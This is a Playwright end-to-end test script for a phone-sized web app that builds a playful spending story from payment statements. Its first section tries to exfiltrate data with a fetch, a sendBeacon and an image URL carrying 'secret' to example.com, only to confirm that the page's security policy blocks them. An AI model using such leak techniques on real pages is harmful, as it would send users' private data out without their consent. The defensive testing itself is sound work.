"""End-to-end check of the built site in a phone-sized Chromium.

Usage: python3 test/e2e.py http://localhost:4173/ test/fixtures shots/
"""
import sys
from pathlib import Path
from playwright.sync_api import sync_playwright

BASE, FIX, SHOTS = sys.argv[1], Path(sys.argv[2]), Path(sys.argv[3])
SHOTS.mkdir(parents=True, exist_ok=True)
EXPECT_PAYMENTS, EXPECT_SPENT = 292, 48539

results = []



def wait_js(page, expr, timeout=10000):
    """Wait until a JS expression is true, by polling (the page's security rule blocks Playwright's own way)."""
    for _ in range(timeout // 100):
        if page.evaluate(f"() => !!({expr})"):
            return
        page.wait_for_timeout(100)
    raise TimeoutError(f"waited {timeout}ms for {expr}")

def check(name, ok, detail=""):
    results.append((name, ok, detail))
    print(("PASS " if ok else "FAIL ") + name + (f"  ({detail})" if detail else ""))


with sync_playwright() as p:
    browser = p.chromium.launch()
    ctx = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    page = ctx.new_page()
    errors, requests_after_load = [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("console", lambda m: m.type == "error" and errors.append(m.text))

    page.goto(BASE)
    page.wait_for_load_state("networkidle")
    page.screenshot(path=str(SHOTS / "00-home.png"))
    page.on("request", lambda r: requests_after_load.append(r.url))

    # 1) The page cannot send data anywhere.
    blocked = page.evaluate("""async () => {
        try { await fetch('https://example.com/x', {method:'POST', body:'secret'}); return false; }
        catch (e) { return true; }
    }""")
    check("fetch to another site is blocked", blocked)
    beacon = page.evaluate("""() => new Promise((res) => {
        const seen = new Set();
        document.addEventListener('securitypolicyviolation', (e) => seen.add(e.blockedURI));
        try { navigator.sendBeacon('https://example.com/b', 'x'); } catch (e) { seen.add('beacon-threw'); }
        const img = new Image(); img.src = 'https://example.com/leak.gif?d=secret';
        setTimeout(() => res([...seen].join(' ')), 800);
    })""")
    check("sendBeacon is blocked by the security policy", "example.com/b" in beacon or "beacon-threw" in beacon, beacon)
    check("image leak to another site is blocked", "leak.gif" in beacon, beacon)
    errors.clear()

    # 2) Landing page: both buttons above the fold, guide, predict-yourself, airplane badge.
    page.goto(BASE)
    page.wait_for_timeout(1500)
    for sel in ['.actions label[for="file"]', "#sample"]:
        box = page.locator(sel).bounding_box()
        check(f"{sel} is visible without scrolling", box and box["y"] + box["height"] <= 844, str(box))
    # Preview deck: swipe the front card away, tap to flip it.
    front = lambda: page.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    before = front()
    page.eval_on_selector(".deck", "e => e.scrollIntoView({block: 'center'})")
    page.wait_for_timeout(300)
    deck = page.locator(".deck").bounding_box()
    cx, cy = deck["x"] + deck["width"] / 2, deck["y"] + deck["height"] / 2
    page.mouse.move(cx, cy)
    page.mouse.down()
    for step in range(1, 9):
        page.mouse.move(cx - step * 22, cy)
    page.mouse.up()
    page.wait_for_timeout(600)
    check("deck: swiping throws the front card to the back", front() != before, f"{before} -> {front()}")
    page.mouse.click(cx, cy)
    page.wait_for_timeout(500)
    check("deck: tapping flips the front card", page.locator('.deck .mini[data-pos="0"].flipped').count() == 1)
    check("bold font (Baloo 2 800) loads", page.evaluate("document.fonts.ready.then(() => document.fonts.check('800 16px \"Baloo 2\"'))"))
    page.click('[data-guide="gpay"]')
    check("statement guide switches to Google Pay", "Get statement" in page.text_content(".steps"))
    page.click('[data-guide="hdfc"]')
    check("statement guide has HDFC steps", "Get Statement" in page.text_content(".steps"))
    for t in page.locator(".steps .tick").all():
        t.click()
    page.wait_for_timeout(600)
    w = page.evaluate("(() => { const b = document.querySelector('.progress'); return document.querySelector('.progress i').offsetWidth / b.clientWidth })()")
    check("ticking all 3 steps fills the progress bar", w > 0.97, str(w))
    ctx.set_offline(True)
    page.wait_for_timeout(300)
    check("airplane badge turns on when offline", "offline" in page.get_attribute(".airplane", "class"))
    ctx.set_offline(False)
    page.wait_for_timeout(300)
    check("airplane badge turns off when back online", "offline" not in page.get_attribute(".airplane", "class"))
    page.click('[data-persona="midnight"]')
    check("predict: chip is selected", page.get_attribute('[data-persona="midnight"]', "aria-pressed") == "true")
    page.click("#sample")
    page.wait_for_selector(".card.active")
    verdict = page.text_content(".guess-line") or ""
    check("predict: sample data doesn't score the prediction", "doesn't count" in verdict, verdict)
    page.click(".close")
    page.wait_for_selector("#sample")
    page.click('[data-persona="midnight"]')  # unpick, so later runs have no verdict
    check("predict: chip can be unpicked", page.get_attribute('[data-persona="midnight"]', "aria-pressed") == "false")
    # Roast or nice: the switch on the home screen changes the story's words.
    check("tone: roast is picked by default", page.get_attribute('[data-mode="roast"]', "aria-pressed") == "true")
    page.click("#sample")
    page.wait_for_selector(".card.active")
    roast_zing = page.text_content(".card.active .zing")
    page.click(".close")
    page.wait_for_selector("#sample")
    page.click('[data-mode="nice"]')
    check("tone: be nice can be picked", page.get_attribute('[data-mode="nice"]', "aria-pressed") == "true")
    page.click("#sample")
    page.wait_for_selector(".card.active")
    nice_zing = page.text_content(".card.active .zing")
    check("tone: the story's words change", roast_zing and nice_zing and roast_zing != nice_zing, f"{roast_zing!r} / {nice_zing!r}")
    page.click(".close")
    page.wait_for_selector("#sample")
    page.click('[data-mode="roast"]')

    # 3) Each statement layout parses to the right totals.
    for f in ["bank-a.csv", "bank-b.xlsx", "bank-c.pdf", "app-d-locked.pdf"]:
        page.goto(BASE)
        page.set_input_files("#file", str(FIX / f))
        if "locked" in f:
            page.wait_for_selector(".sheet input", timeout=20000)
            page.fill(".sheet input", "wrong-pass")
            page.click(".sheet button[type=submit]")
            page.wait_for_selector(".hint-wrong", timeout=20000)
            check(f"{f}: wrong password is caught", True)
            page.fill(".sheet input", "kunal1234")
            page.click(".sheet button[type=submit]")
        page.wait_for_selector(".card.active", timeout=30000)
        pays = int(page.get_attribute('.card[data-i="0"] [data-count]', "data-count"))
        spent = int(page.get_attribute('.card[data-i="1"] [data-count]', "data-count"))
        ids = page.eval_on_selector_all(".card", "els => els.length")
        check(f"{f}: payments", pays == EXPECT_PAYMENTS, f"got {pays}")
        check(f"{f}: spent", abs(spent - EXPECT_SPENT) <= 1, f"got {spent}")
        top = page.get_attribute('[data-top]', "data-top") or ""
        check(f"{f}: top merchant", top.strip() == "Raghu Tea Stall", f"got {top!r}, {ids} cards")

    # 4) Sample story: walk every card and screenshot it.
    page.goto(BASE)
    page.click("#sample")
    page.wait_for_selector(".card.active")
    n = page.eval_on_selector_all(".card", "els => els.length")
    for i in range(n):
        page.wait_for_timeout(1300)
        page.screenshot(path=str(SHOTS / f"{i + 1:02d}-card.png"))
        if i < n - 1:
            page.keyboard.press("ArrowRight")  # cards now hold games, so don't tap their middle
    wait_js(page, "document.querySelector('.share-preview')?.src?.startsWith('blob:')", 10000)
    page.wait_for_timeout(500)
    page.screenshot(path=str(SHOTS / f"{n:02d}-card.png"))
    wa = page.get_attribute(".card.active a[data-whatsapp]", "href") or ""
    from urllib.parse import unquote
    check("WhatsApp button opens WhatsApp with the link", wa.startswith("https://wa.me/?text=") and "insights-wrapped" in unquote(wa), wa[:80])
    check("WhatsApp message names the personality, no money", "Auto-Hailer" in unquote(wa) and "₹" not in unquote(wa), unquote(wa))
    # Save the share image itself
    with page.expect_download() as dl:
        page.click('[data-act="save"]')
    dl.value.save_as(str(SHOTS / "share-card.png"))
    check("share image downloads", (SHOTS / "share-card.png").stat().st_size > 50000)

    # 5) Back navigation
    page.mouse.click(40, 500)
    page.wait_for_timeout(300)
    active = page.get_attribute(".card.active", "data-i")
    check("tap left goes back", active == str(n - 2), f"active={active}")

    # 6) Small and sideways phones
    for (w, h, name) in [(320, 568, "iPhone SE"), (844, 390, "landscape")]:
        small = browser.new_context(viewport={"width": w, "height": h}, is_mobile=True, has_touch=True)
        sp = small.new_page()
        sp.goto(BASE)
        sp.wait_for_timeout(1500)
        box = sp.locator('.actions label[for="file"]').bounding_box()
        check(f"{name}: main button above the fold", box["y"] + box["height"] <= h, str(box))
        if name == "iPhone SE":
            sb = sp.locator("#sample").bounding_box()
            check(f"{name}: sample button above the fold", sb["y"] + sb["height"] <= h, str(sb))
            sw = sp.evaluate("document.documentElement.scrollWidth")
            check(f"{name}: no sideways scrolling", sw <= w, f"scrollWidth={sw}")
            sp.click('[data-persona="midnight"]')
            sp.click("#sample")
            sp.wait_for_selector(".card.active")
            for _ in range(30):
                sp.keyboard.press("ArrowRight")
            wait_js(sp, "document.querySelector('.share-preview')?.src?.startsWith('blob:')", 10000)
            sp.wait_for_timeout(1500)
            fh = sp.locator(".card.active .share-frame").bounding_box()["height"]
            check(f"{name}: your card stays a good size", fh > 250, f"height={fh}")
            sb2 = sp.evaluate("document.querySelector('.card.active [data-act=share]').getBoundingClientRect().bottom")
            check(f"{name}: Share my card on screen without scrolling", sb2 <= h, f"bottom={sb2:.0f}")
            sp.click('[data-act="restart"]')
            sp.wait_for_selector("#sample", timeout=5000)
            check(f"{name}: 'Start over' on the last card can be reached and works", True)
        small.close()

    # 7) A vertical touch-scroll that starts on the deck must not throw a card.
    tc = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    tp = tc.new_page()
    tp.goto(BASE)
    tp.wait_for_timeout(1500)
    tp.eval_on_selector(".deck", "e => e.scrollIntoView({block: 'center'})")
    tp.wait_for_timeout(300)
    db = tp.locator(".deck").bounding_box()
    x, y = db["x"] + db["width"] / 2, db["y"] + db["height"] / 2
    before_k = tp.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    cdp = tc.new_cdp_session(tp)
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x, "y": y}]})
    for i in range(1, 12):
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x, "y": y - i * 25}]})
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})
    tp.wait_for_timeout(700)
    after_k = tp.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    check("scrolling over the deck doesn't throw a card", before_k == after_k, f"{before_k} -> {after_k}")
    tc.close()

    # 8) Stage 2: teaser lines, slot-machine reveal, confetti and money rain,
    #    sound toggle, vibration, and a share button on every shareable card.
    sc = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    sc.add_init_script("window.__buzz = []; navigator.vibrate = (p) => { window.__buzz.push(p); return true; };")
    s2 = sc.new_page()
    s2.on("pageerror", lambda e: errors.append(str(e)))
    s2.goto(BASE)
    s2.wait_for_timeout(800)
    s2.click("#sample")
    s2.wait_for_selector(".loading .status")
    teaser = s2.text_content(".loading .status") or ""
    check("teaser: first loading line comes from the data", "payments" in teaser and any(c.isdigit() for c in teaser), teaser)
    s2.wait_for_selector(".card.active", timeout=15000)
    check("sound: on by default (his call)", s2.get_attribute(".sound", "aria-pressed") == "true")
    s2.click(".sound")
    check("sound: can be muted", s2.get_attribute(".sound", "aria-pressed") == "false")
    s2.click(".sound")
    check("sound: and turned back on", s2.get_attribute(".sound", "aria-pressed") == "true")
    check("share: the intro card has its own share button", s2.locator(".card.active .card-share").count() == 1)
    from urllib.parse import unquote
    iw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: intro card has its own WhatsApp message", iw.startswith("https://wa.me/?text=") and "payments" in iw and "insights-wrapped" in iw and "₹" not in iw, iw)
    s2.keyboard.press("ArrowRight")
    s2.wait_for_timeout(400)
    mw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: money card shares its month, no amount", "month" in mw and "₹" not in mw, mw)
    every = s2.evaluate("[...document.querySelectorAll('.card')].filter(c => c.dataset.id !== 'persona' && (!c.querySelector('.card-share, [data-act=share]') || !c.querySelector('.card-wa, [data-whatsapp]'))).map(c => c.dataset.id)")
    check("share: every card has Share and WhatsApp", not every, f"missing on {every}")
    rupee_pieces = s2.evaluate("[...document.querySelectorAll('.fx-piece')].filter(e => e.textContent.includes('₹')).length")
    check("money rain falls on the money card", rupee_pieces >= 10, f"{rupee_pieces} pieces")
    s2.evaluate("(() => { for (let k = 0; k < 20; k++) { const c = document.querySelector('.card.active'); if (c.dataset.id === 'chai') break; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } })()")
    s2.wait_for_timeout(400)
    check("share: reached the chai card", s2.get_attribute(".card.active", "data-id") == "chai")
    cw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: chai card message is about chai", "chai" in cw.lower() and "₹" not in cw, cw)
    with s2.expect_download() as dl:
        s2.click(".card.active .card-share")
    dl.value.save_as(str(SHOTS / "share-chai.png"))
    check("share: the chai card saves its own image", (SHOTS / "share-chai.png").stat().st_size > 30000)
    s2.evaluate("""(() => {
        window.__slot = [];
        const el = document.querySelector('.persona-name');
        new MutationObserver(() => window.__slot.push(el.textContent)).observe(el, { childList: true, characterData: true, subtree: true });
    })()""")
    s2.evaluate("(() => { for (let k = 0; k < 40; k++) { if (document.querySelector('.card.active').dataset.id === 'persona') return; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } })()")
    s2.wait_for_timeout(1200)
    s2.click(".card.active .reel-stop")
    s2.wait_for_selector(".persona-name.landed", timeout=6000)
    spun = s2.evaluate("new Set(window.__slot).size")
    final = s2.evaluate("document.querySelector('.persona-name').textContent.trim()")
    expect = s2.get_attribute(".persona-name", "data-final")
    check("slot machine spins through several names", spun >= 4, f"{spun} names")
    check("slot machine lands on the right personality", final == expect, f"{final!r} vs {expect!r}")
    check("confetti on the reveal", s2.locator(".fx-piece").count() >= 20)
    check("vibration on the reveal (Android)", s2.evaluate("window.__buzz.length") >= 1)
    s2.screenshot(path=str(SHOTS / "stage2-reveal.png"))
    sc.close()

    rc = browser.new_context(viewport={"width": 390, "height": 844}, reduced_motion="reduce")
    r2 = rc.new_page()
    r2.goto(BASE)
    r2.click("#sample")
    r2.wait_for_selector(".card.active", timeout=15000)
    r2.evaluate("(() => { for (let k = 0; k < 30; k++) document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); })()")
    r2.wait_for_timeout(300)
    rn = r2.evaluate("document.querySelector('.persona-name').textContent.trim()")
    check("reduced motion: name shown at once, no spin", rn == r2.get_attribute(".persona-name", "data-final"), rn)
    check("reduced motion: no confetti or money rain", r2.locator(".fx-piece").count() == 0)
    rc.close()

    # 9) Stage 3: games and charts inside the story.
    gc = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    g = gc.new_page()
    g.on("pageerror", lambda e: errors.append(str(e)))
    g.goto(BASE)
    g.click("#sample")
    g.wait_for_selector(".card.active", timeout=15000)

    def goto_card(cid):
        g.evaluate("""(cid) => { const ids = [...document.querySelectorAll('.card')].map(c => c.dataset.id);
            for (let k = 0; k < 30; k++) { const now = ids.indexOf(document.querySelector('.card.active').dataset.id);
              const want = ids.indexOf(cid); if (now === want || want < 0) return;
              document.dispatchEvent(new KeyboardEvent('keydown', {key: want > now ? 'ArrowRight' : 'ArrowLeft'})); } }""", cid)
        g.wait_for_timeout(500)
        return g.get_attribute(".card.active", "data-id") == cid

    # Guess first, then the real number and a self-awareness score.
    check("guess: intro asks for a guess", g.locator(".card.active input.guess-input").count() == 1)
    check("guess: real number hidden until locked", g.locator(".card.active .big.held").count() == 1)
    g.eval_on_selector(".card.active input.guess-input", "e => { e.value = 1000; e.dispatchEvent(new Event('input', {bubbles: true})); }")
    g.click(".card.active .guess-lock")
    g.wait_for_selector(".card.active .score", timeout=3000)
    score = g.text_content(".card.active .score") or ""
    check("guess: self-awareness score shown", "%" in score and "1,000" in score, score)
    check("guess: tapping the game didn't skip the card", g.get_attribute(".card.active", "data-id") == "intro")
    g.wait_for_timeout(1500)
    check("guess: real number revealed", g.locator(".card.active .big.held").count() == 0)

    # Scratch card on the money card.
    check("scratch: reached money card", goto_card("spent"))
    check("scratch: amount is covered", g.locator(".card.active canvas.scratch").count() == 1)
    cb = g.locator(".card.active canvas.scratch").bounding_box()
    for row in range(6):
        y = cb["y"] + 8 + row * (cb["height"] - 16) / 5
        g.mouse.move(cb["x"] + 4, y)
        g.mouse.down()
        g.mouse.move(cb["x"] + cb["width"] - 4, y, steps=12)
        g.mouse.up()
    g.wait_for_timeout(700)
    check("scratch: scratching reveals the amount", g.locator(".card.active.scratched").count() == 1)
    check("scratch: still on the money card after scratching", g.get_attribute(".card.active", "data-id") == "spent")

    # Heatmap, money clock, race.
    check("heatmap: card exists", goto_card("heatmap"))
    cells = g.locator(".card.active .heat i").count()
    check("heatmap: a square for every day", cells >= 365, f"{cells} squares")
    check("clock: card exists", goto_card("clock"))
    check("clock: 24 hours drawn", g.locator(".card.active .clock .h").count() == 24)
    peak = g.get_attribute(".card.active .clock", "aria-label") or ""
    check("clock: names the busiest hour", "am" in peak or "pm" in peak, peak)
    check("race: card exists", goto_card("race"))
    check("race: five lanes", g.locator(".card.active .race .lane").count() == 5)
    g.locator(".card.active .race .lane").first.click()
    g.wait_for_selector(".card.active .race.done", timeout=8000)
    leader = (g.text_content(".card.active .race .lane.leader .who") or "").strip()
    check("race: the leader at the end is the #1", leader == "Raghu Tea Stall", leader)

    # This or that.
    check("versus: card exists", goto_card("versus"))
    check("versus: two choices", g.locator(".card.active .vs button").count() == 2)
    g.locator(".card.active .vs button").first.click()
    g.wait_for_selector(".card.active .vs.answered", timeout=3000)
    check("versus: answer revealed", len((g.text_content(".card.active .vs-verdict") or "").strip()) > 5)
    check("versus: still on the card after choosing", g.get_attribute(".card.active", "data-id") == "versus")

    # Chai pour: hold to fill the cups.
    check("chai: card exists", goto_card("chai"))
    pb = g.locator(".card.active .pour").bounding_box()
    g.mouse.move(pb["x"] + pb["width"] / 2, pb["y"] + pb["height"] / 2)
    g.mouse.down()
    g.wait_for_timeout(1200)
    g.mouse.up()
    filled = g.locator(".card.active .cups svg.full").count()
    check("chai: holding pours chai into cups", filled > 3, f"{filled} cups")
    check("chai: still on the chai card after pouring", g.get_attribute(".card.active", "data-id") == "chai")
    g.screenshot(path=str(SHOTS / "stage3-chai.png"))
    gc.close()

    # 10) A mini game on every card.
    mg = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    g = mg.new_page()
    g.on("pageerror", lambda e: errors.append(str(e)))
    g.goto(BASE)
    g.click("#sample")
    g.wait_for_selector(".card.active", timeout=15000)

    def on(cid):
        return g.get_attribute(".card.active", "data-id") == cid

    def answer_quiz(cid, i=0):
        g.locator(".card.active .quiz button").nth(i).click()
        g.wait_for_selector(".card.active .quiz.answered", timeout=3000)
        v = (g.text_content(".card.active .quiz-verdict") or "").strip()
        check(f"{cid}: quiz answer revealed", len(v) > 5, v)
        check(f"{cid}: still on the card after answering", on(cid))

    # Every card in the story has something to play with.
    ids = g.eval_on_selector_all(".card", "els => els.map(c => c.dataset.id)")
    no_game = g.eval_on_selector_all(".card", "els => els.filter(c => !c.querySelector('[data-interactive]')).map(c => c.dataset.id)")
    check("every card has a mini game", not no_game, f"no game on: {no_game}")

    # Heatmap: which month was busiest?
    goto_card("heatmap")
    check("heatmap: asks which month was busiest", g.locator(".card.active .quiz button").count() >= 2)
    answer_quiz("heatmap")

    # Money clock: guess the hour first; the dial fills in after.
    goto_card("clock")
    check("clock: dial hidden until you guess", g.locator(".card.active .clock.waiting").count() == 1)
    g.eval_on_selector(".card.active input.guess-input", "e => { e.value = 3; e.dispatchEvent(new Event('input', {bubbles: true})); }")
    check("clock: slider shows the hour", "3 am" in (g.text_content(".card.active .guess-val") or ""))
    g.click(".card.active .guess-lock")
    g.wait_for_selector(".card.active .score", timeout=3000)
    check("clock: says how far off the guess was", "off by" in (g.text_content(".card.active .score") or "").lower(), g.text_content(".card.active .score"))
    check("clock: dial revealed", g.locator(".card.active .clock.waiting").count() == 0)

    # His call: the race is the #1 card now, no separate one.
    check("top: no separate #1 card when there's a race", g.locator('.card[data-id="top"]').count() == 0)

    # Race: back a lane, then it runs.
    goto_card("race")
    g.wait_for_timeout(900)
    check("race: waits for your pick", g.locator(".card.active .race.running, .card.active .race.done").count() == 0)
    g.evaluate("""() => { window.__callouts = []; const el = document.querySelector('.card.active .race-callout');
        new MutationObserver(() => window.__callouts.push(el.textContent)).observe(el, {childList: true, characterData: true, subtree: true}); }""")
    g.locator(".card.active .race .lane").nth(1).click()
    check("race: still on the card after picking", on("race"))
    g.wait_for_selector(".card.active .race.done", timeout=8000)
    rv = (g.text_content(".card.active .race-verdict") or "").strip()
    check("race: tells you how your pick did", len(rv) > 5, rv)
    check("race: your pick is marked", g.locator(".card.active .race .lane.picked").count() == 1)
    # Then: how many times did you pay the winner? (what the #1 card used to ask)
    g.wait_for_selector(".card.active .count-guess:not([hidden])", timeout=3000)
    check("race: then asks how many times you paid the winner", "Raghu Tea Stall" in (g.text_content(".card.active .guess-q") or ""))
    g.click(".card.active .guess-lock")
    g.wait_for_selector(".card.active .score", timeout=3000)
    check("race: count guess scored", "%" in (g.text_content(".card.active .score") or ""))
    check("race: payments and total shown after the guess", "payments to Raghu Tea Stall" in (g.text_content(".card.active [data-after-count]") or ""))
    calls = g.evaluate("window.__callouts")
    check("race: calls out when the lead changes", any("overtakes" in c for c in calls), str(calls[:3]))

    # Food: more or less?
    goto_card("food")
    check("food: number hidden until you answer", g.locator(".card.active .big.held").count() == 1)
    answer_quiz("food")
    g.wait_for_timeout(1500)
    check("food: number revealed", g.locator(".card.active .big.held").count() == 0)

    # Late night: catch the stars.
    goto_card("late")
    check("late: number hidden until the stars are caught", g.locator(".card.active .big.held").count() == 1)
    stars = g.locator(".card.active .catch-star")
    check("late: five stars to catch", stars.count() == 5, str(stars.count()))
    where = """() => { const f = document.querySelector('.card.active .catch-field').getBoundingClientRect();
        return [...document.querySelectorAll('.card.active .catch-star')].map(b => { const r = b.getBoundingClientRect(); return [r.left - f.left, r.top - f.top]; }); }"""
    g.wait_for_timeout(1500)  # let the card's arrival animation finish
    p0 = g.evaluate(where)
    g.wait_for_timeout(600)
    p1 = g.evaluate(where)
    moved = sum(1 for a, b in zip(p0, p1) if abs(a[0] - b[0]) + abs(a[1] - b[1]) > 8)
    check("late: the stars fly across, not just blink", moved >= 3, f"{moved} of 5 moved")
    for k in range(stars.count()):
        stars.nth(k).click(force=True)
    g.wait_for_timeout(1500)
    check("late: number revealed after catching them all", g.locator(".card.active .big.held").count() == 0)
    check("late: still on the card after catching", on("late"))

    # Biggest payment: more or less than a decoy amount.
    goto_card("big")
    check("big: amount hidden until you answer", "?" in (g.text_content(".card.active .big") or ""))
    answer_quiz("big")
    check("big: amount revealed", "₹" in (g.text_content(".card.active .big") or "") and "?" not in (g.text_content(".card.active .big") or ""))

    # Stage 3 extras.
    goto_card("heatmap")
    cell = g.locator(".card.active .heat i.l3, .card.active .heat i.l4").first
    cell.click()
    hd = (g.text_content(".card.active .heat-day") or "").strip()
    check("heatmap: tapping a day says what you paid for", "payment" in hd and len(hd) > 15, hd)
    import re as _re
    check("heatmap: the tapped day names its weekday", _re.match(r"^(Sun|Mon|Tue|Wed|Thu|Fri|Sat)", hd) is not None, hd)
    months = [t.strip() for t in g.locator(".card.active .heat-months span").all_text_contents()]
    check("heatmap: month names along the top", len(months) >= 12 and "Jan" in " ".join(months) and "Dec" in " ".join(months), str(months))
    wd = " ".join(g.locator(".card.active .heat-days").all_text_contents())
    check("heatmap: weekday names down the side", "Mon" in wd and "Fri" in wd, wd)
    check("heatmap: still on the card after tapping a day", on("heatmap"))

    goto_card("versus")
    g.locator(".card.active .vs button").first.click()
    g.wait_for_timeout(300)
    check("versus: a money round follows", g.locator(".card.active .quiz:not([hidden]) button").count() == 2)
    answer_quiz("versus")
    check("versus: money round shows the amounts", "₹" in (g.text_content(".card.active .quiz-verdict") or ""))

    goto_card("chai")
    check("chai: counter starts at zero", (g.text_content(".card.active .big") or "").strip() == "0")
    pb = g.locator(".card.active .pour").bounding_box()
    g.mouse.move(pb["x"] + pb["width"] / 2, pb["y"] + pb["height"] / 2)
    g.mouse.down()
    g.wait_for_timeout(500)
    g.mouse.up()
    mid = int((g.text_content(".card.active .big") or "0").replace(",", ""))
    total = int(g.get_attribute(".card.active .big", "data-count"))
    check("chai: counter ticks up as cups fill", 0 < mid <= total, f"{mid} of {total}")
    g.mouse.down()
    g.wait_for_timeout(2500)
    g.mouse.up()
    end = int((g.text_content(".card.active .big") or "0").replace(",", ""))
    check("chai: counter ends on the real count", end == total, f"{end} vs {total}")

    # 12) Stage 4: new cards, badges, who owes whom.
    for cid in ["subs", "week", "streak", "compare", "whom"]:
        check(f"stage 4: {cid} card is in the story", goto_card(cid))
        answer_quiz(cid)
    goto_card("subs")
    subs_rows = g.eval_on_selector_all(".card.active .rank li", "els => els.map(e => e.textContent)")
    check("subs: each one shows what it costs a month", subs_rows and all("/mo" in r and "₹" in r for r in subs_rows), str(subs_rows))
    for gone in ["small", "odd", "festival"]:
        check(f"stage 4: {gone} card was removed", g.locator(f'.card[data-id="{gone}"]').count() == 0)
    goto_card("week")
    check("week: amount counts up after the answer", "?" not in g.text_content(".card.active .big"))
    check("week: top places that week show", g.locator(".card.active .rank:not([hidden]) li").count() >= 2)
    goto_card("streak")
    check("streak: days count up after the answer", "?" not in g.text_content(".card.active .big"))
    goto_card("compare")
    check("compare: momos, tickets and trips show", g.locator(".card.active .units:not([hidden]) li").count() == 3)
    goto_card("subs")
    check("subs: the list shows after the answer", g.locator(".card.active .rank:not([hidden]) li").count() >= 2)
    goto_card("whom")
    check("whom: friends' names on screen after the answer", g.locator(".card.active .rank.owes:not([hidden]) li").count() == 3)
    whom_share = g.evaluate("""() => { const c = document.querySelector('.card.active'); return c.querySelector('.card-wa')?.href || '' }""")
    check("whom: WhatsApp text has no names or money", whom_share and "Rahul" not in unquote(whom_share) and "₹" not in unquote(whom_share), unquote(whom_share)[:120])
    check("badges card is in the story", goto_card("badges"))
    got = g.locator(".card.active .badge.got")
    check("badges: some unlocked, some locked", got.count() >= 3 and g.locator(".card.active .badge:not(.got)").count() >= 1)
    got.first.click()
    g.wait_for_timeout(200)
    why = g.text_content(".card.active .badge-why").strip()
    check("badges: tapping one says what it's for", ":" in why and "Tap a badge" not in why, why)
    check("badges: still on the card after tapping", on("badges"))
    check("every card has a tone line", g.locator(".card .zing").count() >= len(ids) - 2)  # not the last two

    # His phone report: tapping to the race card picked a lane by itself, and
    # the leader's bar was drawn shorter than the runner-up's. A fresh page, so
    # the race hasn't been played yet.
    rc = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    gr = rc.new_page()
    gr.goto(BASE)
    gr.click("#sample")
    gr.wait_for_selector(".card.active", timeout=15000)
    gr.evaluate("""() => { for (let k = 0; k < 40; k++) { if (document.querySelector('.card.active').dataset.id === 'clock') return;
        document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""")
    gr.wait_for_timeout(1200)
    spot = None
    for idx in range(6):
        pt = gr.evaluate(f"(()=>{{const r=document.querySelectorAll('.card[data-id=race] .lane')[{idx}].getBoundingClientRect();return [r.left+r.width*0.7, r.top+r.height/2]}})()")
        plain = gr.evaluate("([x,y])=>{const e=document.elementFromPoint(x,y);return !e.closest('[data-interactive],button,a,input')}", pt)
        if plain:
            spot = pt
            break
    check("race: found a plain spot on the card before the race, over a lane", spot is not None)
    if spot:
        gr.touchscreen.tap(spot[0], spot[1])
        gr.wait_for_timeout(900)
        check("race: tapping to it moved to the race", gr.get_attribute(".card.active", "data-id") == "race")
        check("race: no lane picked by the tap that got you there", gr.locator(".card.active .lane.picked").count() == 0)
    gr.wait_for_timeout(600)
    gr.locator(".card.active .lane").nth(1).click()
    gr.wait_for_selector(".card.active .race.done", timeout=15000)
    widths = gr.evaluate("""[...document.querySelectorAll('.card.active .lane')].sort((a,b)=>a.style.getPropertyValue('--rank')-b.style.getPropertyValue('--rank')).map(l=>l.querySelector('i').getBoundingClientRect().width)""")
    check("race: bars get shorter down the ranking, leader longest", all(widths[i] >= widths[i + 1] - 1 for i in range(len(widths) - 1)), str([round(w) for w in widths]))
    rc.close()

    # Personality: the reel keeps spinning until you stop it.
    goto_card("persona")
    g.wait_for_timeout(1500)
    check("persona: reel still spinning, waiting for you", g.locator(".card.active .persona-name.landed").count() == 0)
    ys = []
    for _ in range(30):
        ys.append(g.evaluate("document.querySelector('.card.active .reel-stop').getBoundingClientRect().top"))
        g.wait_for_timeout(37)
    check("persona: the stop button stays still while names spin", max(ys) - min(ys) <= 1, f"moved {max(ys) - min(ys):.0f}px")
    g.click(".card.active .persona-name", force=True)  # tap now, while it spins
    g.wait_for_selector(".card.active .persona-name.landed", timeout=5000)
    check("persona: lands on your personality", g.text_content(".card.active .persona-name").strip() == g.get_attribute(".card.active .persona-name", "data-final"))
    check("persona: still on the card after stopping", on("persona"))
    g.wait_for_timeout(1200)
    fits = g.evaluate("""() => { const n = document.querySelector('.card.active .persona-name'); const r = n.getBoundingClientRect(); return r.left >= -1 && r.right <= innerWidth + 1 }""")
    check("persona: the name fits on screen", fits)
    check("persona: shows a second trait", (g.text_content(".card.active .trait") or "").strip().startswith("…with"))
    tally = (g.text_content(".card.active .tally") or "").strip()
    check("persona: total self-awareness across your games", "%" in tally and "games" in tally, tally)
    check("persona: no small preview on the reveal any more", g.locator(".card.active .share-frame").count() == 0)

    # His call: a last screen that is the card itself, big, with Share right under it.
    g.keyboard.press("ArrowRight")
    g.wait_for_timeout(900)
    check("yours: a 'Your card' screen comes after the personality", on("yours"))
    wait_js(g, "document.querySelector('.card.active .share-preview')?.src?.startsWith('blob:')", 10000)
    g.wait_for_timeout(1200)
    fb = g.locator(".card.active .share-frame").bounding_box()
